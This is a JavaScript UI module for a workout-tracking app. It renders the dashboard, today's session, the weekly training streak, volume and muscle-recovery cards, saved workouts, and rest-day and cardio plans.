import { state, save, setPhase, setWeek, setPlanDays, setProgram, setProfile, logWorkout, clearLog, resetAll, updateProfile, formatWeight, toDisplayWeight, toStoredWeight, weightUnitLabel, displayName, currentStreak, localDateStr, setGoals, pruneIdMap, cleanCustomExercise, cleanMetricDefs, cleanMetricLog, setExPref, renameSavedWorkout, deleteSavedWorkout } from '../store.js';
import { rankWidgetHTML } from './achievements.js';
import { p500DashCardHTML } from './project500.js';
import { deliver } from './photo-share.js';
import { weeklyGoal, trainingWeek } from '../engine/gamify.js';
import { buildPhaseWorkouts, buildTargets, goalNotes, generateProgram } from '../engine/generator.js';
import { GOAL_OPTIONS, LEVEL_OPTIONS, PHASE_NAMES, PHASE_DESCS, EXERCISES, goalsOf, goalNames, exerciseAvailable, toItemSet } from '../data/exercises.js';
import { calcBMR, calcTDEE, calcMacros, ACTIVITY_MULTIPLIERS } from '../engine/bmr.js';
import { renderCardioLog } from './cardio-log.js';
import { logRowHTML } from './history.js';
import { exPhotoURL, exThumbHTML } from './modal.js';
import { exRowsHTML, exListHTML, sessionBriefHTML, sessionFactsHTML, sessionStatsHTML, fitNoteHTML, fitToday, forLogger, saveSession, easyOfferHTML, muscleTileHTML, recoveryNow, weekNow } from './session-view.js';
import { estMinutes } from '../engine/session-fit.js';
import { WEEK, dayIndex, todayPlan, arrange, moveWorkouts, phaseOfWeek, keyOf } from '../engine/week-plan.js';
import { freshSplit, byFreshness } from '../engine/recovery.js';
import { photoLayer, pageHeader, toast, sheet, sure, icon } from './ui.js';
import { keepCardHTML, keepCopy, backupNudgeHTML, putRoutes } from './vault.js';
import { cleanRoute } from '../engine/past.js';
import { nextSession } from './programs.js';
import { coachTodayHTML } from './coach.js';
import { gamesRowHTML } from './games.js';
import { reviewNudgeHTML } from './review.js';
import { requestNotifyPermission, setting, ALARMS, canRingSilent, applyAudioSettings, ring, hush, cue, speak } from './feedback.js';

// [id, name, page, card, accent, second colour, third]. The colours repeat the
// ones in style.css, because a tile shows a theme that is not the one in use.
const THEMES = [
  ['With a scene', [
    ['sunset', 'Sunset', '#150e1e', '#21172d', '#ff8a5c', '#c79bff', '#ffcf6b'],
    ['neon', 'Night drive', '#0b0920', '#161333', '#ff5fb2', '#35dcff', '#ffd23f'],
    ['volt', 'Volt', '#080906', '#141611', '#d2ff2e', '#7cc7ff', '#ffb84d'],
    ['lagoon', 'Lagoon', '#061719', '#0d2427', '#ff8f73', '#46dbe6', '#ffd479'],
    ['pitch', 'Match day', '#08160d', '#102317', '#ffc83d', '#8fcbff', '#62dd7f'],
    ['arcade', 'Arcade', '#0a0d2b', '#141842', '#ffd60a', '#4cc9f0', '#7ae582'],
    ['sherbet', 'Sherbet', '#fff5f0', '#ffffff', '#cf1f63', '#1b6fae', '#0a7a53'],
    ['varsity', 'Varsity', '#f4eddd', '#fffaf0', '#bd2418', '#1f4e9c', '#895300'],
  ], true],
  ['Plain', [
    ['heat', 'Carbon', '#0b0b0d', '#17171a', '#ff6a1a', '#5fb0e8', '#36d17c'],
    ['forge', 'Machinist', '#0d0d0b', '#141412', '#ff6b1a', '#7ab3c8', '#ffb347'],
    ['instrument', 'Instrument', '#0c1116', '#0f151a', '#4fd0e0', '#ffb020', '#5be0a0'],
    ['steel', 'Steel', '#060c12', '#0d1820', '#36b4e4', '#40ffb8', '#60c8f4'],
    ['ambient', 'Ambient', '#07070f', '#0d0d1c', '#8b74ff', '#40d8f8', '#00e8cc'],
    ['ember', 'Ember', '#0e0808', '#181010', '#ff7828', '#ffd060', '#ffaa40'],
    ['day', 'Daylight', '#f5f0e8', '#ece7dc', '#b44107', '#346c89', '#007744'],
    ['vivid', 'Sport vivid', '#eeeeec', '#ffffff', '#c13c0b', '#2e69fa', '#0b8652'],
  ]],
];
const themeTile = ([id, name, bg, card, a, b, c], scene) => {
  const on = (state.settings?.theme || 'heat') === id;
  return `<button class="theme-swatch${on ? ' active' : ''}" onclick="setTheme('${id}')" aria-pressed="${on}">
    <span class="tw" style="background-color:${bg}${scene ? `;background-image:url(src/scenes/${id}.svg)` : ''}"><span class="tw-card" style="background:${card}"><i style="height:40%;background:${b}"></i><i style="height:62%;background:${c}"></i><i style="height:100%;background:${a}"></i><b style="background:${a}"></b></span></span>
    <span class="theme-name">${name}${on ? ' <em>✓</em>' : ''}</span></button>`;
};

// ── HELPERS ──
const levelLabel = id => LEVEL_OPTIONS.find(l => l.id === id)?.label || id;
const equipLabel = (v) => { const t = String(v || '').replace(/_/g, ' ').trim(); return t ? t[0].toUpperCase() + t.slice(1) : ''; };
function phaseKey(n) { return `phase${n}`; }

// ── SESSION SUMMARIES ──
const DAYS = ['Sunday','Monday','Tuesday','Wednesday','Thursday','Friday','Saturday'];
const esc = (x) => String(x ?? '').replace(/[<>"&]/g, '').replace(/'/g, '&#39;');
// Starts the logger with this session; used by the dashboard and Workout page.
function startCall(w, dayName, phase) {
  const list = JSON.stringify(forLogger(w.exercises)).replace(/'/g, '&#39;');
  return `window.startActiveWorkout("${dayName}-phase${phase}", "${esc(w.label)}", ${list})`;
}
// ── TODAY'S PLACE IN THE PLAN ──
// The session on today, or one from another day this week that was picked in its
// place. Today and Workout both read it here.
let _pick = null;   // { on, day }
function planNow() {
  const p = state.program, t = todayPlan({ split: p.splitDays || [], sessions: state.sessions, log: state.workoutLog, since: Math.max(Number(p.createdAt) || 0, Number(p.since) || 0) });
  const day = DAYS[new Date().getDay()], picked = _pick?.on === localDateStr() && !t.done[_pick.day] ? (p.splitDays || []).find((d) => d.day === _pick.day) : null;
  return { ...t, picked: !!picked, slot: picked || (t.early ? { day, type: 'rest', label: 'Rest' } : t.today), day: picked?.day || day };
}
window.pickSession = (day) => { _pick = day ? { on: localDateStr(), day } : null; cue('select'); window.refreshCurrentPage?.(); window.scrollTo({ top: 0 }); };
// A session missed earlier in the week is offered, never counted against anyone.
function otherSessionHTML(t) {
  const row = (say, day, btn, link) => `<div class="today-alt"><p>${say}</p>${btn ? `<button class="${link ? 'sec-link' : 'btn btn-secondary'}" onclick="pickSession('${day}')">${btn}</button>` : ''}</div>`;
  if (t.picked) return row(t.tomorrow && t.tomorrow.day !== t.day ? `${t.tomorrow.label} is tomorrow. If you are sore then, take it a day later.` : `From ${t.day}.`, '', `Back to today’s plan`, true);
  if (t.slot?.type === 'strength') return t.late ? row(`${t.late.label} from ${t.late.day} is still to do.`, t.late.day, 'Do that instead', true) : '';
  if (t.late) return row(`${t.late.label} from ${t.late.day} is still to do.`, t.late.day, 'Do it today');
  if (t.next) return row(`${t.early ? `You did today’s session on ${new Date(`${t.early}T12:00:00`).toLocaleDateString('en-US', { weekday: 'long' })}. ` : ''}Next is ${t.next.label} on ${t.next.day}.`, t.next.day, 'Do it today', true);
  return '';
}
const PHASE_SAYS = ['', 'More sets than before, to build muscle.', 'Heavier weights and fewer reps.', 'The heaviest sets of the plan, for few reps.'];
function planNoteHTML() {
  const p = state.program, total = p.totalWeeks || 16, w = state.currentWeek, ph = phaseOfWeek(w, total);
  if (p.ended) return `<section class="card nudge" id="plan-ended"><div><h2>That was all ${total} weeks</h2><p>Start again with new exercises, or pick something to work towards.</p></div><div class="nudge-acts"><button class="btn btn-secondary" onclick="planRenew()">Start a new ${total} weeks</button><button class="sec-link" onclick="navigate('coach')">See the goals</button></div></section>`;
  return ph > 1 && ph === state.currentPhase && phaseOfWeek(w - 1, total) < ph ? `<p class="phase-note"><b>New phase, ${PHASE_NAMES[ph - 1].toLowerCase()}.</b> ${PHASE_SAYS[ph - 1]}</p>` : '';
}
const _planCopy = () => JSON.parse(JSON.stringify({ program: state.program, currentPhase: state.currentPhase, currentWeek: state.currentWeek, d: state.profile.daysPerWeek }));
const _planUndo = (b) => ({ label: 'Undo', fn: () => { const { d, ...x } = b; Object.assign(state, x); state.profile.daysPerWeek = d; save(); window.refreshCurrentPage?.(); } });
window.planRenew = () => {
  const b = _planCopy(), days = (state.program.splitDays || []).filter((d) => d.type === 'strength').map((d) => d.day);
  setProgram(generateProgram({ ...state.profile, daysPerWeek: days.length, weeks: state.program.totalWeeks })); setPlanDays(days, 0);
  window.refreshCurrentPage?.(); toast('New plan, week 1', { action: _planUndo(b) });
};

// ── WHICH DAYS ──
let _days = null;
const _daysSay = () => {
  const now = (state.program.splitDays || []).filter((d) => d.type === 'strength').length, n = _days.length;
  return n < 2 || n > 6 ? 'Pick two to six days.' : n === now ? `${n} days. Same workouts, on the days you pick.` : `${n} days instead of ${now}. This builds new workouts. Your week and history stay.`;
};
export const dayChipsHTML = (on, call) => `<div class="day-pick" role="group" aria-label="Training days">${WEEK.map((d) => `<button class="${on.includes(d) ? 'is-on' : ''}" aria-pressed="${on.includes(d)}" aria-label="${d}" onclick="${call}('${d}')">${d.slice(0, 3)}</button>`).join('')}</div>`;
const _daysBody = () => `${dayChipsHTML(_days, 'dayFlip')}<p class="keep-note" aria-live="polite">${_daysSay()}</p>`;
window.daysSheet = () => {
  _days = (state.program?.splitDays || []).filter((d) => d.type === 'strength').map((d) => d.day);
  sheet({ id: 'days-sheet', title: 'Your training days', body: _daysBody(), foot: '<button class="btn btn-fire btn-lg w100" onclick="daysSave()">Save</button>' });
};
window.dayFlip = (d) => {
  _days = _days.includes(d) ? _days.filter((x) => x !== d) : [..._days, d];
  const el = document.querySelector('#days-sheet .modal-body'); el.innerHTML = _daysBody(); el.querySelector(`[aria-label="${d}"]`).focus({ preventScroll: true });
  document.querySelector('#days-sheet .btn-fire').disabled = _days.length < 2 || _days.length > 6;
};
window.daysSave = () => {
  const b = _planCopy(), old = (state.program.splitDays || []).filter((d) => d.type === 'strength').map((d) => d.day);
  if (_days.length < 2 || _days.length > 6) return;
  window.closeSheet('days-sheet'); if (old.length === _days.length && old.every((d) => _days.includes(d))) return;
  if (_days.length !== old.length) {
    const { currentPhase, currentWeek, program } = state;
    state.profile.daysPerWeek = _days.length; setProgram({ ...generateProgram({ ...state.profile, weeks: program.totalWeeks }), weekOf: program.weekOf, createdAt: program.createdAt });
    Object.assign(state, { currentPhase, currentWeek }); state.program.weekOf = program.weekOf;
  }
  setPlanDays(_days, 0); window.refreshCurrentPage?.(); toast('Days changed', { action: _planUndo(b) });
};
// Starts what Today shows, from the end of the first-run questions.
window.startToday = () => document.querySelector('#page-dashboard .today-card [data-start]')?.click();

// ── DASHBOARD ──
export function renderDashboard() {
  const { profile, program, workoutLog } = state, begun = [workoutLog, state.cardioLog, state.activityLog, state.hiitState?.logs, state.nutritionLog, state.bodyLog, state.sleepLog].some((l) => l?.length);
  if (!profile || !program) return '<div style="padding:40px"><p class="dim">No program found. Start onboarding.</p></div>';
  return `
<div class="dash">
  <div class="dash-main">
    ${easyOfferHTML()}${nextSession() ? '' : planNoteHTML()}${_todayCardHTML()}
    ${coachTodayHTML()}
    ${backupNudgeHTML() || reviewNudgeHTML()}
    ${p500DashCardHTML()}
    ${begun ? rankWidgetHTML() : ''}
  </div>
  <div class="dash-side">
    ${_weekCardHTML()}
    ${_volumeCardHTML()}
    ${_recoveryCardHTML()}
  </div>
  ${workoutLog.length ? `
  <section class="dash-recent">
    <div class="sec-head">Recent${workoutLog.length > 3 ? `<button class="sec-link" onclick="navigate('history')">All ${workoutLog.length}</button>` : ''}</div>
    <div class="card list-card">${workoutLog.slice(0, 3).map((l) => logRowHTML(l)).join('')}</div>
  </section>` : ''}
</div>`;
}

// Today: the photo is the first movement of the actual session, from the same
// phaseWorkouts the Workout page renders. Start opens the logger directly.
function _todayCardHTML() {
  const { program, currentPhase, currentWeek, workoutLog } = state;
  const now = new Date();
  // A plan the person put first leads with its next session, whatever the day.
  const next = nextSession(), t = planNow(), dayName = t.day;
  const sched = next ? { label: next.session.label, type: 'strength' } : t.slot;
  const plan = next ? next.session : sched?.type === 'strength' ? program.phaseWorkouts?.[phaseKey(currentPhase)]?.[dayName] : null;
  const fit = next ? next.fit : plan?.exercises?.length ? fitToday(plan.exercises, { grow: true }) : null;
  const w = fit ? { ...plan, exercises: fit.list } : plan;
  const has = !!w?.exercises?.length;
  const done = (workoutLog || []).find((l) => l?.date && l.type !== 'rest' && localDateStr(new Date(l.date)) === localDateStr());
  // Once trained, the photo is from what was actually done, not what was planned.
  const doneIds = done ? (state.sessions || []).find((x) => x.date === done.date)?.exercises?.map((e) => e.exId) : null;
  const photoEx = (doneIds || (has && !done ? w.exercises.map((e) => e.id) : [])).map((id) => EXERCISES[id]).find((e) => e?.imgKey) || null;
  const title = done ? done.label : sched?.label || 'Rest day';
  const when = next ? `${next.prog.name} · Week ${next.week} of ${next.prog.weeks}, session ${next.index + 1} of ${next.of}` : `${now.toLocaleDateString('en-US', { weekday: 'long' })} · Week ${currentWeek} of ${program.totalWeeks}`;
  const stat = (v, l) => `<div><b>${v}</b><span>${l}</span></div>`;
  let stats = '', list = '', cta = '';
  if (done) {
    const s = (state.sessions || []).find((x) => x.date === done.date);
    const sets = s ? s.exercises.reduce((a, e) => a + e.sets.filter((x) => x.completed && !x.warmup && !x.drop).length, 0) : 0;
    stats = [done.duration ? stat(done.duration, 'min') : '', sets ? stat(sets, 'sets') : '', done.totalVolume ? stat(formatWeight(done.totalVolume, false), `${weightUnitLabel()} lifted`) : ''].join('');
    cta = `<div class="today-two"><button class="btn btn-secondary btn-lg" onclick="navigate('workout')">View session</button>${sets && Number.isFinite(s.id) ? `<button class="btn btn-secondary btn-lg" onclick="sessionPicture(${s.id})">Share a picture</button>` : ''}</div>`;
  } else if (has) {
    list = `${sessionBriefHTML(w.exercises)}<h3 class="brief-h">Exercises</h3><div class="today-list">${exRowsHTML(w.exercises.slice(0, 3))}${w.exercises.length > 3 ? `<button class="today-more" onclick="navigate('${next ? 'programs' : 'workout'}')">${w.exercises.length - 3} more</button>` : ''}</div>`;
    cta = `${fitNoteHTML(fit)}<button class="btn btn-fire btn-lg w100" data-start onclick='${next ? `programStartSession(${next.index}, ${next.week})` : startCall(w, dayName, currentPhase)}'>Start workout</button>`;
  } else if (sched?.type === 'cardio') {
    cta = '<button class="btn btn-fire btn-lg w100" onclick="navigate(\'run\')">Start activity</button>';
  } else {
    cta = '<button class="btn btn-secondary btn-lg w100" onclick="navigate(\'workout\')">Recovery plan</button>';
  }
  // One already running comes first: the button goes back to it.
  if (has && !done && document.body.classList.contains('session-on')) cta = '<button class="btn btn-fire btn-lg w100" onclick="openWorkout()">Back to your workout</button>';
  return `
<section class="card today-card${photoEx ? ' has-photo' : ''}">
  <div class="today-top">
    ${photoEx ? photoLayer(exPhotoURL(photoEx, 0), `${photoEx.name}, today's first movement`) : ''}
    <div class="today-id"><div class="today-when">${done ? '<span class="today-done">✓ Completed</span>' : when}</div><h1 class="hero-title">${title}</h1></div>
  </div>
  <div class="today-body">
    ${has && !done ? sessionStatsHTML(w.exercises) : stats ? `<div class="today-stats">${stats}</div>` : `<p class="dim today-note">${sched?.type === 'cardio' ? 'Easy to moderate effort. Track it live or log it afterwards.' : 'Easy movement, sleep and food. The next session is stronger for it.'}</p>`}
    ${cta}
    ${next ? '' : done ? (t.next ? `<div class="today-alt"><p>Next is ${t.next.label} on ${t.next.day}.</p></div>` : '') : otherSessionHTML(t)}
    ${list}
  </div>
</section>`;
}

const _monday = (d = new Date()) => { const m = new Date(d); m.setHours(0, 0, 0, 0); m.setDate(m.getDate() - ((m.getDay() + 6) % 7)); return m; };

// Monday to Sunday against the person's own goal, the same week and number the
// training-week streak uses.
function _weekCardHTML() {
  const { trained, count: n, goal } = trainingWeek();
  const mon = _monday(), today = new Date().toDateString();
  const cells = ['Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat', 'Sun'].map((l, i) => {
    const d = new Date(mon); d.setDate(mon.getDate() + i);
    const on = trained.has(localDateStr(d));
    return `<div class="wk-day ${on ? 'on' : ''} ${d.toDateString() === today ? 'today' : ''}" title="${d.toLocaleDateString([], { weekday: 'long', month: 'short', day: 'numeric' })}${on ? ', trained' : ''}"><span>${l[0]}</span><i>${on ? '✓' : d.getDate()}</i></div>`;
  }).join('');
  return `<section class="card"><div class="card-head"><h2>This week</h2><span>${n >= goal ? `Goal of ${goal} met` : `${n} of ${goal} days`}${n ? ' <button class="sec-link wk-share" onclick="shareOpen(\'week\')">Share</button>' : ''}</span></div><div class="wk-days">${cells}</div>${gamesRowHTML()}</section>`;
}

// Eight weeks of tonnage, and this week against the same point last week.
function _volumeCardHTML() {
  const logs = (state.workoutLog || []).filter((l) => l?.totalVolume > 0);
  if (!logs.length) return '';
  const mon = _monday().getTime(), WK = 7 * 864e5, now = Date.now();
  const wk = Array(8).fill(0); let soFar = 0;
  for (const l of logs) {
    const t = new Date(l.date).getTime();
    const k = Math.round((mon - _monday(new Date(t)).getTime()) / WK);
    if (k >= 0 && k < 8) wk[7 - k] += l.totalVolume;
    if (k === 1 && t <= now - WK) soFar += l.totalVolume;
  }
  const max = Math.max(...wk, 1);
  const pct = soFar > 0 ? Math.round((wk[7] / soFar - 1) * 100) : null;
  return `
<section class="card"><div class="card-head"><h2>Volume</h2><button class="sec-link" onclick="navigate('analytics')">Analytics</button></div>
  <div class="vol-row">
    <div><div class="big-n">${formatWeight(wk[7], false)}<small>${weightUnitLabel()}</small></div>
      <div class="big-sub">${pct == null ? 'this week' : `<span class="${pct >= 0 ? 'up' : ''}">${pct >= 0 ? '+' : '−'}${Math.abs(pct)}%</span> vs this point last week`}</div></div>
    <div class="vol-bars" role="img" aria-label="Training volume, last 8 weeks">${wk.map((v, i) => `<i class="${i === 7 ? 'now' : ''}" style="height:${Math.max(4, (v / max) * 100).toFixed(0)}%"></i>`).join('')}</div>
  </div>
</section>`;
}

// How recovered each muscle is, freshest first, and the session that suits it.
const SMALL = new Set(['lower_back', 'obliques', 'adductors', 'neck']);   // on the body map, not here
function _recoveryCardHTML() {
  if (!(state.sessions || []).length && !(state.cardioLog || []).length) return '';
  const week = Object.fromEntries(weekNow().map((w) => [w.id, w]));
  const rec = recoveryNow(), split = freshSplit(rec, Date.now(), Object.fromEntries(Object.values(week).map((w) => [w.id, w.short])));
  const list = byFreshness(rec).filter((r) => !SMALL.has(r.id));
  const name = (id) => rec.find((r) => r.id === id).label.toLowerCase();
  const tired = list.filter((r) => r.status === 'tired').slice(-3).reverse();
  const names = split ? split.muscles.map(name) : [];
  return `
<section class="card rec-card"><div class="card-head"><h2>Fresh muscles</h2><button class="sec-link" onclick="navigate('bodymap')">Body map</button></div>
  <p class="rec-lead">${split ? `Freshest together: <b>${names.slice(0, -1).join(', ')}${names.length > 1 ? ' and ' : ''}${names.at(-1)}</b>.` : 'Everything has been worked hard lately. A rest day or a walk fits best.'}${tired.length ? ` Still recovering: ${tired.map((r) => r.label.toLowerCase()).join(', ')}.` : ''}</p>
  <div class="mt-row">${list.map((r) => muscleTileHTML(r, r, { note: week[r.id] ? `${week[r.id].done} of ${week[r.id].lo} sets` : '' })).join('')}</div>
  <p class="dim fs13 rec-foot">Sets are this week’s, Monday to Sunday.</p>
  ${split ? `<button class="btn btn-secondary w100" onclick="bodyMapTarget(${JSON.stringify(split.muscles).replace(/"/g, "'")})">Build a ${split.label.toLowerCase()} session</button>` : ''}
</section>`;
}

// ── WORKOUT ──
let _planOpen = false;
window.workoutPlanOpen = (v) => { _planOpen = !!v; };
export function renderWorkout() {
  const { profile, program, currentPhase, currentWeek } = state;
  if (!profile || !program) return '<p class="dim">No program found.</p>';

  const t = planNow(), dayName = t.day, todaySchedule = t.slot;
  const phData   = program.phaseWorkouts?.[phaseKey(currentPhase)];
  const todayWorkout  = todaySchedule?.type === 'strength' ? phData?.[dayName] : null;
  const phaseDesc = PHASE_DESCS[currentPhase - 1] || '';

  return `
<div class="page-header">
  <h1 class="display page-title">${todaySchedule?.label || 'Workout'}</h1>
  <div class="page-sub">${dayName} · ${PHASE_NAMES[currentPhase-1]} phase · Week ${currentWeek} of ${program.totalWeeks}</div>
</div>

${todayWorkout ? renderExerciseCard(todayWorkout, todaySchedule, currentPhase, dayName) : renderNonStrengthDay(todaySchedule, program)}
${otherSessionHTML(t)}

${_savedHTML()}

<!-- CARDIO (if applicable) -->
${todaySchedule?.type === 'cardio' && program.cardioPrescriptions?.length ? renderCardioCard(program.cardioPrescriptions, profile.level) : ''}

<!-- LOG BUTTON -->
<div class="wo-acts">
  <button class="btn btn-secondary btn-lg" id="log-btn" onclick="logToday('${todaySchedule?.label || dayName}','${todaySchedule?.type || 'rest'}')">Mark complete</button>
  <button class="btn btn-secondary btn-lg" onclick="navigate('history')">History</button>
</div>

<!-- Which week you are on is set once and rarely touched, so it sits below
     the workout rather than two rows deep above it. -->
<details class="card wo-plan" ${_planOpen ? 'open' : ''} ontoggle="workoutPlanOpen(this.open)">
  <summary>Phase and week<span>${currentPhase}. ${PHASE_NAMES[currentPhase-1]} · W${currentWeek}</span></summary>
  <p class="dim fs13">${phaseDesc}</p>
  <p class="dim fs13">The week moves on by itself once you have done at least half of its workouts.</p>
  <div class="label">Phase</div>
  <div class="sel-row" role="group" aria-label="Phase">
    ${PHASE_NAMES.map((n, i) => `<button class="wtab ${i+1 === currentPhase ? 'active' : ''}" onclick="changePhase(${i+1})" aria-pressed="${i+1 === currentPhase}">${n}</button>`).join('')}
  </div>
  <div class="label">Week</div>
  <div class="sel-row sel-scroll" role="group" aria-label="Week">
    ${Array.from({length:program.totalWeeks},(_,i)=>i+1).map(w => `<button class="wtab ${w===currentWeek?'active':''}" onclick="changeWeek(${w})" aria-pressed="${w===currentWeek}" aria-label="Week ${w}">${w}</button>`).join('')}
  </div>
</details>
`;
}

function renderExerciseCard(plan, sched, currentPhase, dayName) {
  if (!plan?.exercises?.length) return '<div class="card tc" style="padding:40px"><div class="dim">No exercises defined for this session.</div></div>';
  const fit = fitToday(plan.exercises, { grow: true }), workout = { ...plan, exercises: fit.list };
  return `
<section class="card wo-card">
  ${sessionStatsHTML(workout.exercises)}
  ${fitNoteHTML(fit)}
  <button class="btn btn-fire btn-lg w100" onclick='${startCall(workout, dayName, currentPhase)}'>Start workout</button>
  ${sessionBriefHTML(workout.exercises)}
  ${exListHTML(workout.exercises, (ex) => ({ below: ex.rest ? `rest ${ex.rest}` : '', extra: ex.note || '' }))}
  <button class="btn btn-secondary w100 wo-edit" onclick="planEdit('main','${dayName}')">Edit this workout</button>
</section>
`;
}

// ── SAVED WORKOUTS ──
let _renaming = null;
function _savedHTML() {
  const list = state.savedWorkouts || [];
  if (!list.length) return '';
  return `
<section class="card saved-card" id="saved-workouts"><div class="card-head"><h2>Saved workouts</h2><span>${list.length}</span></div>
  ${list.map((w) => `<div class="saved">
    ${_renaming === w.id ? `<form onsubmit="event.preventDefault();savedRename(${w.id}, this.elements.n.value)"><input name="n" class="saved-in" value="${w.name}" maxlength="60" aria-label="Name"><button class="btn btn-secondary btn-sm">Save</button></form>`
    : `<div class="saved-top"><div><div class="ex-row-name">${w.name}</div><div class="ex-row-sub">${w.exercises.length} exercises · ${estMinutes(fitToday(w.exercises).list)} min</div></div><button class="btn btn-secondary" onclick="savedStart(${w.id})" aria-label="Start ${w.name}">Start</button></div>`}
    ${sessionFactsHTML(w.exercises)}
    <div class="saved-acts"><button class="sec-link" onclick="savedRename(${w.id})">Rename</button><button class="sec-link" onclick="savedSend(${w.id})">Send link</button><button class="sec-link" onclick="savedDelete(${w.id})">Delete</button></div>
  </div>`).join('')}
</section>`;
}
// Written down afterwards: which day, then what it was closest to. The logger
// opens on that day, where exercises can be added, swapped and taken out.
let _past = null;
window.pastWorkout = () => {
  const y = new Date(); y.setDate(y.getDate() - 1);
  const plan = Object.values(state.program?.phaseWorkouts?.[phaseKey(state.currentPhase)] || {}).filter((d) => d?.exercises?.length).map((d) => ({ name: d.label, list: d.exercises }));
  const own = (state.myPlans || []).flatMap((p) => p.days.filter((d) => d.exercises.length).map((d) => ({ name: `${d.label}, ${p.name}`, list: d.exercises })));
  const saved = (state.savedWorkouts || []).map((w) => ({ name: w.name, list: w.exercises })), seen = new Set();
  const again = (state.sessions || []).filter((x) => x.workoutType !== 'mobility' && !seen.has(x.workoutLabel) && seen.add(x.workoutLabel)).slice(0, 6).map((x) => { const a = _again(x.id); return a && { name: x.workoutLabel || 'Workout', list: a.list }; }).filter(Boolean);
  _past = [['Done before', again], ['Saved', saved], ['Your plan', plan], ['My plans', own]].filter(([, l]) => l.length);
  sheet({ id: 'past-sheet', title: 'What did you do?', onClose: () => { _past = null; }, body: `<label class="pc-in">Day<input type="date" class="input" id="past-day" value="${localDateStr(y)}" max="${localDateStr()}"></label>
    ${_past.map(([h, l], i) => `<h3 class="brief-h">${h}</h3>${l.slice(0, 12).map((w, k) => `<button class="pl-from" onclick="pastStart(${i}, ${k})"><span><b>${w.name}</b><small>${w.list.length} exercise${w.list.length === 1 ? '' : 's'}: ${w.list.slice(0, 3).map((e) => EXERCISES[e.id]?.name).filter(Boolean).join(', ')}</small></span></button>`).join('')}`).join('')}
    <p class="keep-note">Soccer, a run or anything else that was not lifting goes under <button class="sec-link" onclick="closeSheet('past-sheet');navigate('activity')">Activity</button>, on any day you choose.</p>` });
};
window.pastStart = (i, k) => {
  const w = _past?.[i]?.[1][k], day = document.getElementById('past-day')?.value; if (!w) return;
  window.closeSheet('past-sheet');
  window.startActiveWorkout(`past-${Date.now()}`, w.name, forLogger(w.list), 'strength');
  window.sessionPast(day);
};
window.savedRename = (id, name) => {
  if (name === undefined) _renaming = _renaming === id ? null : id; else { renameSavedWorkout(id, name); _renaming = null; }
  window.refreshCurrentPage?.();
  document.querySelector('.saved-in')?.select();
};
window.savedDelete = (id) => { const undo = deleteSavedWorkout(id); window.refreshCurrentPage?.(); if (undo) toast('Workout deleted', { action: { label: 'Undo', fn: () => { undo(); window.refreshCurrentPage?.(); } } }); };
window.savedStart = (id) => {
  const w = (state.savedWorkouts || []).find((x) => x.id === id); if (!w) return;
  window.startActiveWorkout(`saved-${w.id}`, w.name, forLogger(fitToday(w.exercises).list), 'strength');
};
// A past session, done again: the same lifts and the sets you did, with today's
// weights worked out from it.
const _again = (id) => {
  const s = (state.sessions || []).find((x) => x.id === id);
  const list = (s?.exercises || []).filter((e) => EXERCISES[e.exId]).map((e) => ({ id: e.exId, sets: Math.max(1, (e.sets || []).filter((x) => x.completed && !x.warmup && !x.drop).length || e.targetSets || 3), reps: e.targetReps || '8–12' }));
  return list.length ? { s, list } : null;
};
window.sessionAgain = (id) => { const x = _again(id); if (x) window.startActiveWorkout(`again-${Date.now()}`, x.s.workoutLabel || 'Workout', forLogger(fitToday(x.list).list), x.s.workoutType || 'strength'); };
// From the summary card the button itself answers: a message would cover it.
window.sessionSave = (id, btn = null) => {
  const x = _again(id); if (!x) return;
  const w = saveSession(x.s.workoutLabel || 'My workout', x.list, { quiet: !!btn });
  if (btn) { btn.textContent = w ? '✓ Saved. Find it under Workout' : 'Not saved: storage is full'; btn.disabled = true; }
};

function renderNonStrengthDay(sched, program) {
  if (!sched) return '<div class="card tc" style="padding:48px"><div class="dim fs13">Rest day — prioritize sleep and hydration.</div></div>';
  if (sched.type === 'rest') {
    return `
<div class="card">
  <div style="display:flex;align-items:center;gap:16px;margin-bottom:20px">
    <div style="font-size:44px">🧘</div>
    <div>
      <div class="display" style="font-size:28px">Active recovery</div>
      <div class="dim fs13 mt8">Light movement accelerates recovery.</div>
    </div>
  </div>
  <div style="display:flex;flex-direction:column;gap:0">
    ${[
      ['🚶','Light Walk','15–20 min','Blood flow and mental reset'],
      ['🌀','Foam Rolling','10–15 min','Quads, hamstrings, IT band, back'],
      ['🤸','Static Stretching','10–15 min','Hip flexors, hamstrings, chest'],
      ['🚿','Contrast Shower','5 min','30s cold / 1 min hot × 3'],
      ['💧','Hydration','All day','Bodyweight (lbs) ÷ 2 = oz of water'],
    ].map(([ic,act,dur,purp]) => `
      <div style="display:flex;align-items:center;gap:14px;padding:13px 0;border-bottom:1px solid var(--border)">
        <span style="font-size:20px;width:26px;text-align:center">${ic}</span>
        <div style="flex:1"><div style="font-weight:500;font-size:14px">${act}</div><div class="muted fs11 mt8">${purp}</div></div>
        <span class="mono muted fs11">${dur}</span>
      </div>
    `).join('')}
  </div>
</div>`;
  }
  return `
<div class="card tc" style="padding:48px">
  <div style="font-size:44px;margin-bottom:16px">${sched.type === 'cardio' ? '🏃' : '⚽'}</div>
  <div class="display" style="font-size:30px;margin-bottom:8px">${sched.label}</div>
  <div class="dim fs13">${sched.type === 'cardio' && program?.cardioPrescriptions?.length
    ? 'See your cardio prescription below ↓'
    : 'Easy movement or full rest — log any cardio you do.'}</div>
  <button class="btn btn-green btn-sm" style="margin-top:16px" onclick="navigate('cardio')">+ Log Cardio →</button>
</div>`;
}

function renderCardioCard(prescriptions, level) {
  return `
<div class="mt24" style="margin-top:24px">
  <div class="sec-head">Cardio prescription</div>
  <div style="display:flex;flex-direction:column;gap:12px">
    ${prescriptions.map(p => `
      <div class="card">
        <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:12px">
          <div class="display" style="font-size:20px">${p.type || p.label}</div>
          <span class="tag t-green">${p.frequency || ''}</span>
        </div>
        <div class="dim fs13 mb16" style="margin-bottom:12px">${p.desc}</div>
        <div style="display:flex;gap:20px;flex-wrap:wrap">
          <div><div class="label">Duration</div><div class="mono fs12 mt8" style="margin-top:4px;color:var(--forge-green)">${p.duration}</div></div>
          <div><div class="label">Zone</div><div class="mono fs12 mt8" style="margin-top:4px">${p.zone}</div></div>
          <div><div class="label">HR range</div><div class="mono fs12 mt8" style="margin-top:4px">${p.hrRange}</div></div>
        </div>
      </div>
    `).join('')}
  </div>
</div>`;
}

// ── SCHEDULE ──
// This week as seven rows, then the next one. A row opens its session. A day
// that went by is offered as still to do, and nothing more is said about it.
const _weekKey = (n) => { const m = _monday(); m.setDate(m.getDate() + 7 * n); return m; };
